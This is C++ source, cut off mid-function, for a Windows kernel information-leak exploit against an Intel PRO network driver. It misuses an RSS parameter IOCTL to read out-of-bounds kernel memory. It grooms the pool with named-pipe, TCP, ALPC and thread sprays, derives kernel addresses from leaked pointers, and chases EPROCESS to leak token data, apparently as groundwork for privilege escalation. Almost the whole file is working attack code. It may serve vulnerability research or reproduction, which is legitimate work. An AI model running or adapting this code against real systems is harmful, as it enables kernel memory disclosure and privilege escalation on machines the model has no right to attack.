#define NOMINMAX
#define WIN32_LEAN_AND_MEAN
// clang-format off: Winsock must precede Windows headers, and sddl.h depends on
// windows.h with this SDK.
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <winternl.h>
#include <sddl.h>
// clang-format on

#include <algorithm>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <cwchar>
#include <map>
#include <string>
#include <tuple>
#include <utility>
#include <vector>

namespace {

constexpr DWORD kIoctlIntelProQuery = 0x00172800u;
constexpr DWORD kIoctlIntelProSet = 0x00172804u;
constexpr DWORD kOidReceiveScaleParameters = 0x00010204u;
constexpr DWORD kWrapperBytes = 12u;
constexpr DWORD kRssHeaderBytesRevision2 = 0x28u;
constexpr WORD kRssFlagsKeyOnlyChanged = 0x0007u;
constexpr WORD kSecretBytes = 40u;
constexpr ULONG kFsctlPipeListen = 0x00110008u;
constexpr ULONG kSprayBufferBytes = 688u;
constexpr size_t kGroomCount = 128;
constexpr size_t kAlpcSprayCount = 1024;
constexpr size_t kLiveThreadCount = 128;
constexpr size_t kBlindglassRounds = 4096;
constexpr size_t kConsensusObservations = 8;
constexpr unsigned kConsensusPositions = 2;
constexpr unsigned kConsensusGeometries = 2;
constexpr size_t kRecurrentObservations = 32;
constexpr unsigned kRecurrentCapacities = 2;
constexpr size_t kRequiredStableBaseObservations = 4;
constexpr size_t kRequiredTransitionObservations = 2;
constexpr size_t kDiscoveryRounds = 4096;
constexpr std::uint64_t kEprocessUniqueProcessIdWindow = 0x1c8u;
constexpr std::uint64_t kEprocessTokenOffset = 0x248u;
constexpr NTSTATUS kStatusPending = static_cast<NTSTATUS>(0x00000103L);
// Run from a task-owned working directory; outputs stay within that directory.
constexpr wchar_t kPostChainReadyPath[] = L"keyhole-ready.txt";
constexpr wchar_t kPostChainReleasePath[] = L"keyhole-release.txt";
constexpr wchar_t kResultPath[] = L"keyhole-result.txt";

using NtFsControlFileType = NTSTATUS(NTAPI *)(HANDLE, HANDLE, PIO_APC_ROUTINE,
                                              PVOID, PIO_STATUS_BLOCK, ULONG,
                                              PVOID, ULONG, PVOID, ULONG);
using NtAlpcCreatePortType = NTSTATUS(NTAPI *)(PHANDLE, POBJECT_ATTRIBUTES,
                                               void *);

struct AlpcPortAttributes {
  ULONG flags;
  SECURITY_QUALITY_OF_SERVICE security_qos;
  SIZE_T max_message_length;
  SIZE_T memory_bandwidth;
  SIZE_T max_pool_usage;
  SIZE_T max_section_size;
  SIZE_T max_view_size;
  SIZE_T max_total_section_size;
  ULONG dup_object_types;
  ULONG reserved;
};

struct HeldRequest {
  HANDLE pipe = INVALID_HANDLE_VALUE;
  HANDLE event = nullptr;
  IO_STATUS_BLOCK iosb{};
  std::vector<BYTE> input;
  std::vector<BYTE> output;
  NTSTATUS status = 0;
};

struct TdxGroom {
  bool wsa_started = false;
  SOCKET listener = INVALID_SOCKET;
  std::vector<SOCKET> clients;
  std::vector<SOCKET> accepted;
  std::vector<HeldRequest> holes;
};

struct AlpcSpray {
  std::vector<HANDLE> ports;
};

struct ThreadSpray {
  HANDLE release = nullptr;
  std::vector<HANDLE> threads;
};

struct BlindglassProbe {
  DWORD key_offset;
  DWORD output_capacity;
};

struct CandidateConsensus {
  size_t observations = 0;
  unsigned position_mask = 0;
  unsigned geometry_mask = 0;
  unsigned capacity_mask = 0;
};

struct DiscoveryObservation {
  size_t round = 0;
  DWORD key_offset = 0;
  std::uint64_t base = 0;
  bool scanner_observation = false;
  std::uint64_t predicted_successor = 0;
  size_t transition_count = 0;
  std::uint64_t predicted_second_successor = 0;
  size_t reverse_transition_count = 0;
  std::uint64_t selected_target = 0;
  size_t follower_depth = 0;
};

struct IoResult {
  BOOL ok = FALSE;
  DWORD gle = ERROR_SUCCESS;
  DWORD bytes = 0;
  DWORD status = 0;
  DWORD result_length = 0;
  std::vector<BYTE> output;
};

template <typename T> T Read(const std::vector<BYTE> &bytes, size_t offset) {
  T value{};
  if (offset <= bytes.size() && sizeof(value) <= bytes.size() - offset) {
    std::memcpy(&value, bytes.data() + offset, sizeof(value));
  }
  return value;
}

template <typename T>
void Write(std::vector<BYTE> &bytes, size_t offset, T value) {
  if (offset <= bytes.size() && sizeof(value) <= bytes.size() - offset) {
    std::memcpy(bytes.data() + offset, &value, sizeof(value));
  }
}

void PrintIdentity() {
  HANDLE token = nullptr;
  DWORD needed = 0;
  if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
    std::printf("IDENTITY_ERROR|gle=%lu\n", GetLastError());
    return;
  }

  GetTokenInformation(token, TokenUser, nullptr, 0, &needed);
  std::vector<BYTE> user(needed);
  LPWSTR sid_text = nullptr;
  if (GetTokenInformation(token, TokenUser, user.data(), needed, &needed)) {
    ConvertSidToStringSidW(
        reinterpret_cast<TOKEN_USER *>(user.data())->User.Sid, &sid_text);
  }

  GetTokenInformation(token, TokenIntegrityLevel, nullptr, 0, &needed);
  std::vector<BYTE> label(needed);
  DWORD integrity = 0;
  if (GetTokenInformation(token, TokenIntegrityLevel, label.data(), needed,
                          &needed)) {
    PSID sid =
        reinterpret_cast<TOKEN_MANDATORY_LABEL *>(label.data())->Label.Sid;
    integrity = *GetSidSubAuthority(
        sid, static_cast<DWORD>(*GetSidSubAuthorityCount(sid) - 1));
  }

  TOKEN_ELEVATION elevation{};
  GetTokenInformation(token, TokenElevation, &elevation, sizeof(elevation),
                      &needed);
  SID_IDENTIFIER_AUTHORITY nt_authority = SECURITY_NT_AUTHORITY;
  PSID admins = nullptr;
  BOOL is_admin = FALSE;
  if (AllocateAndInitializeSid(&nt_authority, 2, SECURITY_BUILTIN_DOMAIN_RID,
                               DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0,
                               &admins)) {
    CheckTokenMembership(nullptr, admins, &is_admin);
    FreeSid(admins);
  }

  std::wprintf(
      L"IDENTITY|pid=%lu|sid=%ls|integrity=0x%lx|elevated=%u|admin=%u\n",
      GetCurrentProcessId(), sid_text ? sid_text : L"unknown", integrity,
      elevation.TokenIsElevated, is_admin != FALSE);
  if (integrity != SECURITY_MANDATORY_MEDIUM_RID ||
      elevation.TokenIsElevated || is_admin)
    std::puts("IDENTITY_WARNING|historical_reproduction_requires_nonadmin_medium");
  if (sid_text)
    LocalFree(sid_text);
  CloseHandle(token);
}

IoResult Invoke(HANDLE handle, DWORD ioctl, const std::vector<BYTE> &input,
                DWORD output_capacity) {
  IoResult result;
  result.output.assign(output_capacity, 0xcc);
  SetLastError(ERROR_SUCCESS);
  result.ok =
      DeviceIoControl(handle, ioctl, const_cast<BYTE *>(input.data()),
                      static_cast<DWORD>(input.size()), result.output.data(),
                      output_capacity, &result.bytes, nullptr);
  result.gle = GetLastError();
  if (result.bytes >= 8) {
    std::memcpy(&result.status, result.output.data() + 4,
                sizeof(result.status));
  }
  if (result.bytes >= kWrapperBytes) {
    std::memcpy(&result.result_length, result.output.data() + 8,
                sizeof(result.result_length));
  }
  return result;
}

IoResult QueryRss(HANDLE handle) {
  std::vector<BYTE> input(sizeof(DWORD));
  Write<DWORD>(input, 0, kOidReceiveScaleParameters);
  return Invoke(handle, kIoctlIntelProQuery, input, 4096);
}

IoResult SetRss(HANDLE handle, const std::vector<BYTE> &payload,
                DWORD logical_payload_length, DWORD output_capacity) {
  std::vector<BYTE> input(kWrapperBytes + payload.size(), 0);
  Write<DWORD>(input, 0, kOidReceiveScaleParameters);
  Write<DWORD>(input, 8, logical_payload_length);
  if (!payload.empty()) {
    std::memcpy(input.data() + kWrapperBytes, payload.data(), payload.size());
  }
  return Invoke(handle, kIoctlIntelProSet, input, output_capacity);
}

bool ExtractPayload(const IoResult &result, std::vector<BYTE> *payload) {
  if (!result.ok || result.status != 0 || result.bytes < kWrapperBytes ||
      result.result_length > result.bytes - kWrapperBytes) {
    return false;
  }
  payload->assign(result.output.begin() + kWrapperBytes,
                  result.output.begin() + kWrapperBytes + result.result_length);
  return true;
}

bool ExtractKey(const std::vector<BYTE> &payload, std::vector<BYTE> *key) {
  if (payload.size() < kRssHeaderBytesRevision2)
    return false;
  const WORD key_size = Read<WORD>(payload, 0x14);
  const DWORD key_offset = Read<DWORD>(payload, 0x18);
  if (key_offset > payload.size() || key_size > payload.size() - key_offset) {
    return false;
  }
  key->assign(payload.begin() + key_offset,
              payload.begin() + key_offset + key_size);
  return true;
}

void PrintBytes(const char *prefix, const std::vector<BYTE> &bytes) {
  std::printf("%s", prefix);
  for (BYTE value : bytes)
    std::printf("%02x", value);
  std::printf("\n");
}

void PrintIo(const char *label, const IoResult &result) {
  std::printf("%s|ok=%u|gle=%lu|bytes=%lu|status=0x%08lx|result_length=%lu\n",
              label, result.ok != FALSE, result.gle, result.bytes,
              result.status, result.result_length);
}

void PrintCanonicalWindows(const char *label, const std::vector<BYTE> &bytes) {
  for (size_t i = 0; i + sizeof(std::uint64_t) <= bytes.size(); ++i) {
    const std::uint64_t value = Read<std::uint64_t>(bytes, i);
    if ((value >> 48) == 0xffff && value != UINT64_MAX) {
      std::printf("%s|offset=%zu|value=0x%016llx\n", label, i,
                  static_cast<unsigned long long>(value));
    }
  }
}

bool QueryAndPrintKey(HANDLE handle, const char *label,
                      std::vector<BYTE> *key_out) {
  const IoResult query = QueryRss(handle);
  PrintIo(label, query);
  std::vector<BYTE> payload;
  if (!ExtractPayload(query, &payload) || !ExtractKey(payload, key_out)) {
    std::printf("%s_PARSE_FAILED\n", label);
    return false;
  }
  char key_label[96]{};
  std::snprintf(key_label, sizeof(key_label), "%s_KEY|hex=", label);
  PrintBytes(key_label, *key_out);
  PrintCanonicalWindows("CANONICAL64", *key_out);
  return true;
}

std::vector<BYTE> MakeKeyOnlyRequest(const std::vector<BYTE> &baseline,
                                     DWORD key_offset, size_t actual_size) {
  std::vector<BYTE> request(actual_size, 0);
  const size_t header_copy =
      (std::min)(request.size(), static_cast<size_t>(kRssHeaderBytesRevision2));
  std::memcpy(request.data(), baseline.data(), header_copy);
  Write<WORD>(request, 4, kRssFlagsKeyOnlyChanged);
  Write<WORD>(request, 0x14, kSecretBytes);
  Write<DWORD>(request, 0x18, key_offset);
  return request;
}

bool Restore(HANDLE handle, const std::vector<BYTE> &baseline) {
  const IoResult restore =
      SetRss(handle, baseline, static_cast<DWORD>(baseline.size()), 4096);
  PrintIo("RESTORE_SET", restore);
  return restore.ok && restore.status == 0;
}

bool QueryKeySilent(HANDLE handle, std::vector<BYTE> *key) {
  const IoResult query = QueryRss(handle);
  std::vector<BYTE> payload;
  return ExtractPayload(query, &payload) && ExtractKey(payload, key) &&
         key->size() == kSecretBytes;
}

bool HoldPipeRequest(size_t index, HeldRequest *request) {
  HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
  auto nt_fs_control = reinterpret_cast<NtFsControlFileType>(
      GetProcAddress(ntdll, "NtFsControlFile"));
  if (!nt_fs_control)
    return false;

  wchar_t name[160]{};
  swprintf_s(name, L"\\\\.\\pipe\\KEYHOLE_CAPACITY_1826_%lu_%zu",
             GetCurrentProcessId(), index);
  request->pipe =
      CreateNamedPipeW(name, PIPE_ACCESS_DUPLEX | FILE_FLAG_OVERLAPPED,
                       PIPE_TYPE_BYTE | PIPE_READMODE_BYTE | PIPE_WAIT, 1, 4096,
                       4096, 0, nullptr);
  request->event = CreateEventW(nullptr, TRUE, FALSE, nullptr);
  if (request->pipe == INVALID_HANDLE_VALUE || !request->event)
    return false;

  request->input.assign(kSprayBufferBytes, 0x41);
  request->output.assign(kSprayBufferBytes, 0xcc);
  request->status = nt_fs_control(
      request->pipe, request->event, nullptr, nullptr, &request->iosb,
      kFsctlPipeListen, request->input.data(),
      static_cast<ULONG>(request->input.size()), request->output.data(),
      static_cast<ULONG>(request->output.size()));
  return request->status == kStatusPending;
}

void ReleaseHoles(std::vector<HeldRequest> *held) {
  for (HeldRequest &request : *held) {
    if (request.pipe != INVALID_HANDLE_VALUE) {
      CancelIoEx(request.pipe, nullptr);
      CloseHandle(request.pipe);
      request.pipe = INVALID_HANDLE_VALUE;
    }
    if (request.event) {
      CloseHandle(request.event);
      request.event = nullptr;
    }
  }
}

void CleanupGroom(TdxGroom *groom) {
  ReleaseHoles(&groom->holes);
  for (SOCKET value : groom->clients) {
    if (value != INVALID_SOCKET)
      closesocket(value);
  }
  for (SOCKET value : groom->accepted) {
    if (value != INVALID_SOCKET)
      closesocket(value);
  }
  if (groom->listener != INVALID_SOCKET) {
    closesocket(groom->listener);
    groom->listener = INVALID_SOCKET;
  }
  if (groom->wsa_started) {
    WSACleanup();
    groom->wsa_started = false;
  }
}

bool BuildTdxGroom(TdxGroom *groom) {
  WSADATA data{};
  if (WSAStartup(MAKEWORD(2, 2), &data) != 0)
    return false;
  groom->wsa_started = true;
  groom->listener = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
  if (groom->listener == INVALID_SOCKET)
    return false;

  sockaddr_in address{};
  address.sin_family = AF_INET;
  address.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
  address.sin_port = 0;
  if (bind(groom->listener, reinterpret_cast<sockaddr *>(&address),
           sizeof(address)) == SOCKET_ERROR ||
      listen(groom->listener, SOMAXCONN) == SOCKET_ERROR) {
    return false;
  }
  int address_length = sizeof(address);
  if (getsockname(groom->listener, reinterpret_cast<sockaddr *>(&address),
                  &address_length) == SOCKET_ERROR) {
    return false;
  }

  groom->holes.reserve(kGroomCount);
  groom->clients.reserve(kGroomCount);
  groom->accepted.reserve(kGroomCount);
  size_t pending = 0;
  for (size_t index = 0; index < kGroomCount; ++index) {
    groom->holes.emplace_back();
    if (HoldPipeRequest(index, &groom->holes.back()))
      ++pending;

    SOCKET client = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (client == INVALID_SOCKET ||
        connect(client, reinterpret_cast<sockaddr *>(&address),
                sizeof(address)) == SOCKET_ERROR) {
      if (client != INVALID_SOCKET)
        closesocket(client);
      break;
    }
    SOCKET accepted = accept(groom->listener, nullptr, nullptr);
    if (accepted == INVALID_SOCKET) {
      closesocket(client);
      break;
    }
    groom->clients.push_back(client);
    groom->accepted.push_back(accepted);
  }
  std::printf("TDX_GROOM_BUILT|requested=%zu|pending_iosb=%zu|tcp_pairs=%zu|"
              "iosb_bytes=%lu\n",
              kGroomCount, pending, groom->clients.size(), kSprayBufferBytes);
  if (pending < kGroomCount / 2 || groom->clients.size() < kGroomCount / 2) {
    return false;
  }

  ReleaseHoles(&groom->holes);
  std::printf("TDX_GROOM_HOLES_RELEASED|count=%zu|tcp_pairs_held=%zu\n",
              groom->holes.size(), groom->clients.size());
  return true;
}

void CleanupAlpcSpray(AlpcSpray *spray) {
  for (HANDLE port : spray->ports) {
    if (port)
      CloseHandle(port);
  }
  spray->ports.clear();
}

bool BuildAlpcSpray(AlpcSpray *spray) {
  HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
  auto create_port = reinterpret_cast<NtAlpcCreatePortType>(
      GetProcAddress(ntdll, "NtAlpcCreatePort"));
  if (!create_port)
    return false;
  OBJECT_ATTRIBUTES object_attributes{};
  object_attributes.Length = sizeof(object_attributes);
  AlpcPortAttributes attributes{};
  attributes.security_qos.Length = sizeof(SECURITY_QUALITY_OF_SERVICE);
  attributes.security_qos.ImpersonationLevel = SecurityIdentification;
  attributes.security_qos.ContextTrackingMode = SECURITY_STATIC_TRACKING;
  attributes.security_qos.EffectiveOnly = TRUE;
  attributes.max_message_length = 0x1000;
  attributes.max_pool_usage = 0x100000;
  spray->ports.reserve(kAlpcSprayCount);
  NTSTATUS last_status = 0;
  for (size_t index = 0; index < kAlpcSprayCount; ++index) {
    HANDLE port = nullptr;
    last_status = create_port(&port, &object_attributes, &attributes);
    if (last_status < 0 || !port)
      break;
    spray->ports.push_back(port);
  }
  std::printf("ALPC_SPRAY_BUILT|requested=%zu|created=%zu|"
              "last_status=0x%08lx\n",
              kAlpcSprayCount, spray->ports.size(),
              static_cast<unsigned long>(last_status));
  return spray->ports.size() == kAlpcSprayCount;
}

DWORD WINAPI LiveThreadWorker(void *context) {
  const HANDLE release = static_cast<HANDLE>(context);
  return WaitForSingleObject(release, 600000) == WAIT_OBJECT_0 ? 0 : 1;
}

void CleanupThreadSpray(ThreadSpray *spray) {
  const bool released = spray->release && SetEvent(spray->release) != FALSE;
  size_t completed = 0;
  for (HANDLE thread : spray->threads) {
    if (WaitForSingleObject(thread, 30000) == WAIT_OBJECT_0)
      ++completed;
    CloseHandle(thread);
  }
  const size_t closed = spray->threads.size();
  spray->threads.clear();
  if (spray->release)
    CloseHandle(spray->release);
  spray->release = nullptr;
  std::printf("LIVE_THREAD_SPRAY_CLEANUP|released=%u|completed=%zu|"
              "handles_closed=%zu\n",
              released, completed, closed);
}

bool BuildLiveThreadSpray(ThreadSpray *spray) {
  spray->release = CreateEventW(nullptr, TRUE, FALSE, nullptr);
  if (!spray->release)
    return false;
  spray->threads.reserve(kLiveThreadCount);
  for (size_t index = 0; index < kLiveThreadCount; ++index) {
    HANDLE thread =
        CreateThread(nullptr, 0, LiveThreadWorker, spray->release, 0, nullptr);
    if (!thread)
      break;
    spray->threads.push_back(thread);
  }
  const bool enough = spray->threads.size() >= kLiveThreadCount / 2;
  std::printf("LIVE_THREAD_SPRAY|requested=%zu|created=%zu|"
              "handles_held=%zu|release_signaled=0|enough=%u\n",
              kLiveThreadCount, spray->threads.size(), spray->threads.size(),
              enough);
  return enough;
}

bool IsCanonicalKernelPointer(std::uint64_t value) {
  return (value >> 48) == 0xffff && value != UINT64_MAX;
}

bool IsEprocessAligned(std::uint64_t value) {
  return IsCanonicalKernelPointer(value) && (value & 0xfffu) == 0x080u;
}

unsigned CountBits(unsigned value) {
  unsigned count = 0;
  while (value != 0) {
    count += value & 1u;
    value >>= 1;
  }
  return count;
}

bool PersistPostChainReady(std::uint64_t eprocess, std::uint64_t token_target,
                           std::uint64_t observed_token) {
  char text[320]{};
  const int length = _snprintf_s(
      text, sizeof(text), _TRUNCATE,
      "POST_CHAIN_READY|pid=%lu|eprocess=0x%016llx|"
      "token_target=0x%016llx|observed_token=0x%016llx|"
      "rss_restored=1\r\n",
      GetCurrentProcessId(), static_cast<unsigned long long>(eprocess),
      static_cast<unsigned long long>(token_target),
      static_cast<unsigned long long>(observed_token));
  if (length <= 0)
    return false;
  HANDLE file =
      CreateFileW(kPostChainReadyPath, GENERIC_WRITE, FILE_SHARE_READ, nullptr,
                  CREATE_NEW, FILE_ATTRIBUTE_NORMAL, nullptr);
  if (file == INVALID_HANDLE_VALUE)
    return false;
  DWORD written = 0;
  const bool ok = WriteFile(file, text, static_cast<DWORD>(length), &written,
                            nullptr) != FALSE &&
                  written == static_cast<DWORD>(length) &&
                  FlushFileBuffers(file) != FALSE;
  CloseHandle(file);
  return ok;
}

bool WaitForPostChainRelease(bool *timed_release) {
  constexpr ULONGLONG kObservationWindowMilliseconds = 180000;
  const ULONGLONG deadline = GetTickCount64() + kObservationWindowMilliseconds;
  while (GetTickCount64() < deadline) {
    if (GetFileAttributesW(kPostChainReleasePath) != INVALID_FILE_ATTRIBUTES) {
      *timed_release = false;
      return true;
    }
    Sleep(50);
  }
  *timed_release = true;
  return false;
}

bool IsPositiveTargetReachable(std::uint64_t target, std::uint64_t base) {
  if (base > UINT64_MAX - kWrapperBytes)
    return false;
  const std::uint64_t payload = base + kWrapperBytes;
  if (target <= payload)
    return false;
  const std::uint64_t delta = target - payload;
  return delta <= UINT32_MAX - kSecretBytes;
}

bool ExtractSelfBase(const std::vector<BYTE> &leaked, DWORD probe_offset,
                     std::uint64_t *base, unsigned *pair_mask) {
  std::uint64_t inferred_base = 0;
  unsigned mask = 0;
  for (size_t index = 0; index < 4; ++index) {
    const std::uint64_t left = Read<std::uint64_t>(leaked, index * 8);
    const std::uint64_t right = Read<std::uint64_t>(leaked, (index + 1) * 8);
    if (left != right || (left >> 48) != 0xffff || left == UINT64_MAX)
      continue;
    const std::uint64_t self_pointer_offset =
        static_cast<std::uint64_t>(probe_offset) + kWrapperBytes + index * 8;
    if (left <= self_pointer_offset)
      continue;
    const std::uint64_t candidate = left - self_pointer_offset;
    if ((candidate & 0xfff) != 0xcc0)
      continue;
    if (inferred_base != 0 && inferred_base != candidate)
      return false;
    inferred_base = candidate;
    mask |= 1u << index;
  }
  if (inferred_base == 0)
    return false;
  *base = inferred_base;
  *pair_mask = mask;
  return true;
}

struct DependentReadResult {
  bool attempted = false;
  bool returned = false;
  std::uint64_t predecessor = 0;
  std::uint64_t predicted_base = 0;
  std::uint64_t target = 0;
  DWORD key_offset = 0;
  DWORD output_capacity = 0;
  size_t round = 0;
  size_t forward_count = 0;
  size_t reverse_count = 0;
  IoResult set_result;
  std::vector<BYTE> key;
};

bool PerformDependentRead(HANDLE handle, const std::vector<BYTE> &baseline,
                          DWORD logical_length, std::uint64_t target,
                          const char *label, DependentReadResult *result) {
  constexpr DWORD kProbeOffsets[] = {
      0x3d4u, 0x274u, 0x284u, 0x294u, 0x2a4u, 0x2b4u, 0x2c4u, 0x2d4u,
      0x2e4u, 0x2f4u, 0x304u, 0x314u, 0x324u, 0x334u, 0x344u, 0x354u,
      0x364u, 0x374u, 0x384u, 0x394u, 0x3b4u, 0x3c4u, 0x3e4u, 0x3f4u,
      0x404u, 0x414u, 0x424u, 0x434u, 0x444u, 0x454u,
  };
  constexpr DWORD kProbeOutputCapacities[] = {0x280u, 0x2a0u, 0x270u, 0x25cu};
  static_assert(kDiscoveryRounds % _countof(kProbeOutputCapacities) == 0);
  constexpr size_t kRoundsPerCapacity =
      kDiscoveryRounds / _countof(kProbeOutputCapacities);
  using TransitionKey = std::tuple<DWORD, DWORD, std::uint64_t>;
  std::map<TransitionKey, std::map<std::uint64_t, size_t>> first_transitions;
  std::map<TransitionKey, std::map<std::uint64_t, size_t>> second_transitions;
  std::map<TransitionKey, size_t> stable_base_observations;
  std::vector<BYTE> target_request =
      MakeKeyOnlyRequest(baseline, 0x274u, baseline.size());
  size_t scan_index = 0;
  bool follower = false;
  size_t follower_depth = 0;
  DWORD follower_offset = 0;
  std::uint64_t scanner_base = 0;
  size_t self_observations = 0;

  std::printf("DEPENDENT_STAGE_BEGIN|label=%s|target=0x%016llx|"
              "maximum_rounds=%zu|address_oracle=none\n",
              label, static_cast<unsigned long long>(target), kDiscoveryRounds);
  for (size_t round = 0; round < kDiscoveryRounds; ++round) {
    const size_t capacity_index = round / kRoundsPerCapacity;
    const DWORD capacity = kProbeOutputCapacities[capacity_index];
    if (round % kRoundsPerCapacity == 0) {
      follower = false;
      follower_depth = 0;
      std::printf("DEPENDENT_CAPACITY_BEGIN|label=%s|index=%zu|"
                  "output_capacity=0x%08lx|round=%zu\n",
                  label, capacity_index, capacity, round);
    }
    const bool was_follower = follower;
    const DWORD probe_offset =
        was_follower ? follower_offset
                     : kProbeOffsets[scan_index++ % _countof(kProbeOffsets)];
    const std::vector<BYTE> request =
        MakeKeyOnlyRequest(baseline, probe_offset, baseline.size());
    const IoResult set = SetRss(handle, request, logical_length, capacity);
    if (!set.ok || set.status != 0) {
      std::printf("DEPENDENT_SET_FAILED|label=%s|round=%zu|ok=%u|gle=%lu|"
                  "status=0x%08lx\n",
                  label, round, set.ok, set.gle, set.status);
      break;
    }
    std::vector<BYTE> leaked;
    if (!QueryKeySilent(handle, &leaked)) {
      std::printf("DEPENDENT_QUERY_FAILED|label=%s|round=%zu\n", label, round);
      break;
    }
    std::uint64_t base = 0;
    unsigned pair_mask = 0;
    if (!ExtractSelfBase(leaked, probe_offset, &base, &pair_mask)) {
      follower = false;
      follower_depth = 0;
      continue;
    }
    ++self_observations;
    std::printf("DEPENDENT_SELF_BASE|label=%s|round=%zu|"
                "output_capacity=0x%08lx|key_offset=0x%08lx|"
                "pair_mask=0x%x|base=0x%016llx\n",
                label, round, capacity, probe_offset, pair_mask,
                static_cast<unsigned long long>(base));
    const size_t stable_count =
        ++stable_base_observations[{capacity, probe_offset, base}];
    if (stable_count >= kRequiredStableBaseObservations &&
        IsPositiveTargetReachable(target, base)) {
      const std::uint64_t offset64 = target - (base + kWrapperBytes);
      result->attempted = true;
      result->predecessor = base;
      result->predicted_base = base;
      result->target = target;
      result->key_offset = static_cast<DWORD>(offset64);
      result->output_capacity = capacity;
      result->round = round;
      result->forward_count = stable_count;
      result->reverse_count = 0;
      Write<DWORD>(target_request, 0x18, result->key_offset);
      result->set_result =
          SetRss(handle, target_request, logical_length, capacity);
      if (result->set_result.ok && result->set_result.status == 0 &&
          QueryKeySilent(handle, &result->key)) {
        result->returned = true;
      }
      std::printf("DEPENDENT_STAGE_GEOMETRY|label=%s|round=%zu|"
                  "prediction=stable-same-capacity-offset-base|"
                  "stable_count=%zu|predicted_base=0x%016llx|"
                  "target=0x%016llx|key_offset=0x%08lx|"
                  "output_capacity=0x%08lx|external_gate=0\n",
                  label, round, stable_count,
                  static_cast<unsigned long long>(base),
                  static_cast<unsigned long long>(target), result->key_offset,
                  capacity);
      PrintIo("DEPENDENT_TARGET_SET", result->set_result);
      if (result->returned) {
        char prefix[96]{};
        std::snprintf(prefix, sizeof(prefix),
                      "DEPENDENT_TARGET_KEY|label=%s|hex=", label);
        PrintBytes(prefix, result->key);
        PrintCanonicalWindows("DEPENDENT_TARGET_CANONICAL64", result->key);
      }
      std::printf("DEPENDENT_STAGE_RESULT|label=%s|attempted=1|returned=%u|"
                  "self_observations=%zu\n",
                  label, result->returned, self_observations);
      return result->returned;
    }
    if (was_follower) {
      auto &successors =
          follower_depth == 1
              ? first_transitions[{capacity, probe_offset, scanner_base}]
              : second_transitions[{capacity, probe_offset, scanner_base}];
      ++successors[base];
      if (follower_depth < 2) {
        scanner_base = base;
        ++follower_depth;
      } else {
        follower = false;
        follower_depth = 0;
      }
      continue;
    }

    std::uint64_t successor = 0;
    size_t forward_count = 0;
    const auto forward = first_transitions.find({capacity, probe_offset, base});
    if (forward != first_transitions.end() && forward->second.size() == 1) {
      successor = forward->second.begin()->first;
      forward_count = forward->second.begin()->second;
    }
    size_t reverse_count = 0;
    const auto reverse =
        second_transitions.find({capacity, probe_offset, successor});
    if (successor != 0 && reverse != second_transitions.end() &&
        reverse->second.size() == 1) {
      reverse_count = reverse->second.begin()->second;
    }
    const bool qualified = forward_count >= kRequiredTransitionObservations &&
                           reverse_count >= kRequiredTransitionObservations &&
                           successor != base &&
                           IsPositiveTargetReachable(target, successor);
    if (!qualified) {
      follower = true;
      follower_depth = 1;
      follower_offset = probe_offset;
      scanner_base = base;
      continue;
    }

    const std::uint64_t offset64 = target - (successor + kWrapperBytes);
    if (offset64 > UINT32_MAX - kSecretBytes)
      continue;
    result->attempted = true;
    result->predecessor = base;
    result->predicted_base = successor;
    result->target = target;
    result->key_offset = static_cast<DWORD>(offset64);
    result->output_capacity = capacity;
    result->round = round;
    result->forward_count = forward_count;
    result->reverse_count = reverse_count;
    Write<DWORD>(target_request, 0x18, result->key_offset);
    result->set_result =
        SetRss(handle, target_request, logical_length, capacity);
    if (result->set_result.ok && result->set_result.status == 0 &&
        QueryKeySilent(handle, &result->key)) {
      result->returned = true;
    }
    std::printf("DEPENDENT_STAGE_GEOMETRY|label=%s|round=%zu|"
                "forward_count=%zu|reverse_count=%zu|"
                "predecessor=0x%016llx|predicted_base=0x%016llx|"
                "target=0x%016llx|key_offset=0x%08lx|"
                "output_capacity=0x%08lx|external_gate=0\n",
                label, round, forward_count, reverse_count,
                static_cast<unsigned long long>(base),
                static_cast<unsigned long long>(successor),
                static_cast<unsigned long long>(target), result->key_offset,
                capacity);
    PrintIo("DEPENDENT_TARGET_SET", result->set_result);
    if (result->returned) {
      char prefix[96]{};
      std::snprintf(prefix, sizeof(prefix),
                    "DEPENDENT_TARGET_KEY|label=%s|hex=", label);
      PrintBytes(prefix, result->key);
      PrintCanonicalWindows("DEPENDENT_TARGET_CANONICAL64", result->key);
    }
    std::printf("DEPENDENT_STAGE_RESULT|label=%s|attempted=1|returned=%u|"
                "self_observations=%zu\n",
                label, result->returned, self_observations);
    return result->returned;
  }
  std::printf("DEPENDENT_STAGE_RESULT|label=%s|attempted=%u|returned=0|"
              "self_observations=%zu\n",
              label, result->attempted, self_observations);
  return false;
}

bool PersistDirectTokenResult(std::uint64_t eprocess, size_t blindglass_round,
                              std::uint64_t token_base,
                              std::uint64_t token_target, DWORD token_offset,
                              DWORD output_capacity,
                              std::uint64_t observed_token,
                              const std::vector<BYTE> &token_key, size_t round,
                              size_t transition_count) {
  constexpr char kHex[] = "0123456789abcdef";
  char prefix[768]{};
  const int length = _snprintf_s(
      prefix, sizeof(prefix), _TRUNCATE,
      "BLINDGLASS_EPROCESS_CHASE_TOKEN_RESULT|blindglass_round=%zu|"
      "eprocess=0x%016llx|round=%zu|transition_count=%zu|"
      "base=0x%016llx|target=0x%016llx|key_offset=0x%08lx|"
      "output_capacity=0x%08lx|observed_token=0x%016llx|"
      "observed_pointer=0x%016llx|address_oracle=none|token_key=",
      blindglass_round, static_cast<unsigned long long>(eprocess), round,
      transition_count, static_cast<unsigned long long>(token_base),
      static_cast<unsigned long long>(token_target), token_offset,
      output_capacity, static_cast<unsigned long long>(observed_token),
      static_cast<unsigned long long>(observed_token & ~0xfull));
  if (length <= 0)
    return false;
  std::string record(prefix, static_cast<size_t>(length));
  for (BYTE value : token_key) {
    record.push_back(kHex[value >> 4]);
    record.push_back(kHex[value & 0x0f]);
  }
  record.append("\r\n");
  HANDLE file =
      CreateFileW(kResultPath, GENERIC_WRITE, FILE_SHARE_READ, nullptr,
                  CREATE_NEW, FILE_ATTRIBUTE_NORMAL, nullptr);
  if (file == INVALID_HANDLE_VALUE)
    return false;
  DWORD written = 0;
  const bool ok =
      record.size() <= MAXDWORD &&
      WriteFile(file, record.data(), static_cast<DWORD>(record.size()),
